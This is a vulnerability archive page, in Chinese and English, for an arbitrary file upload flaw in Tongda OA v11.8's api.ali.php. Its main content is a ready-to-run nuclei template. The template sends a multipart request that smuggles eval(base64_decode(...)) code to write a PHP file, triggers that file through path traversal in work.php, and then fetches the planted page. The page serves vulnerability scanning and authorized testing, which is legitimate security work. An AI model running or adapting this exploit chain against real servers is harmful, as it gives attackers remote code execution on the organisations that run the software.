---
title: 'tongda-api-file-upload: Tongda OA v11.8 api.ali.php - Arbitrary File Upload'
cve: ''
severity: 高危
type: ''
vendor: tongda2000
product: Tongda OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-api-file-upload.yaml
biupoc_url: https://poc.biu.life/ti/mPl-eMPoUDrHadsZBA3YyFs2n4PGi3t7RNH5HtPwsR-l_yUvTt-KLNqlnRwbUCDX_wBQHM5CIwG3wXkXbx029ku1n7INNVaSkRB6wntfAHg1CgwsGdggHetswg
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-api.ali.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16195551.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/emadshanab/goby-poc/blob/main/Tongda-OA-api.ali.php-RCE.json
- https://s4e.io/tools/tongda-oa-api-arbitrary-file-upload-scanner
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32178
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-privateupload-file-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/tongda-oa-v118-getwayphp-remote-file-inclution_25634
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/RCEraser/cve/blob/main/tongda.md
---

# tongda-api-file-upload: Tongda OA v11.8 api.ali.php - Arbitrary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mPl-eMPoUDrHadsZBA3YyFs2n4PGi3t7RNH5HtPwsR-l_yUvTt-KLNqlnRwbUCDX_wBQHM5CIwG3wXkXbx029ku1n7INNVaSkRB6wntfAHg1CgwsGdggHetswg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Tongda OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Tongda OA v11.8 api.ali.php has an arbitrary file upload vulnerability. An attacker can upload malicious files to control the server through the vulnerability.

## PoC

```yaml
id: tongda-api-file-upload

info:
  name: Tongda OA v11.8 api.ali.php - Arbitrary File Upload
  author: SleepingBag945
  severity: critical
  description: |
    Tongda OA v11.8 api.ali.php has an arbitrary file upload vulnerability. An attacker can upload malicious files to control the server through the vulnerability.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/tongda-oa-api-ali-upload.yaml
  metadata:
    verified: true
    max-request: 3
    fofa-query: app="TDXK-通达OA"
  tags: tongda,oa,fileupload,intrusive,vuln

http:
  - raw:
      - |
        POST /mobile/api/api.ali.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=502f67681799b07e5de6b503655f5cae
        Accept-Encoding: gzip

        --502f67681799b07e5de6b503655f5cae
        Content-Disposition: form-data; name="file"; filename="{{randstr}}.json"
        Content-Type: application/octet-stream

        {"modular":"AllVariable","a":"ZmlsZV9wdXRfY29udGVudHMoJy4uLy4uL2ZiNjc5MGY0LnBocCcsJzw/cGhwIHBocGluZm8oKTs/PicpOw==","dataAnalysis":"{"a":"錦',$BackData[dataAnalysis] => eval(base64_decode($BackData[a])));/*"}"}
        --502f67681799b07e5de6b503655f5cae--
      - |
        GET /inc/package/work.php?id=../../../../../myoa/attach/approve_center/{{trim_prefix(date_time("%Y%M", unix_time()),"20")}}/%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E.fb6790f4  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded
      - |
        GET /{{randstr}}.php  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200 && status_code_2 == 200 && status_code_3 == 200'
          - 'contains(body_2,"+OK") && contains(body_3,"phpinfo")'
        condition: and
# digest: 4b0a004830460221009f4e8afc7f640b04ac1989631be588cf5237b2c6e80c0f8a232055732fda64a90221009796de210406558f26adde9f61f0242da36249846606fca68b8240721184e14f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_tongda-api-file-upload-tongda-oa-v11-8-api-ali-php-arbitrary-file-upload.yaml`](../../pocs/2025/2025_tongda-api-file-upload-tongda-oa-v11-8-api-ali-php-arbitrary-file-upload.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/tongda/tongda-api-file-upload.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E9%80%9A%E8%BE%BEOA-v11.8-api.ali.php-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/hmesed/p/16195551.html
- https://peiqi.wgpsec.org/wiki/oa/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.html
- https://github.com/emadshanab/goby-poc/blob/main/Tongda-OA-api.ali.php-RCE.json
- https://s4e.io/tools/tongda-oa-api-arbitrary-file-upload-scanner
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=32178
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/tongda/tongda-oa-privateupload-file-upload.yaml
- https://pentest-tools.com/vulnerabilities-exploits/tongda-oa-v118-getwayphp-remote-file-inclution_25634
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E9%80%9A%E8%BE%BEOA/%E9%80%9A%E8%BE%BEOA%20v11.8%20api.ali.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://github.com/RCEraser/cve/blob/main/tongda.md
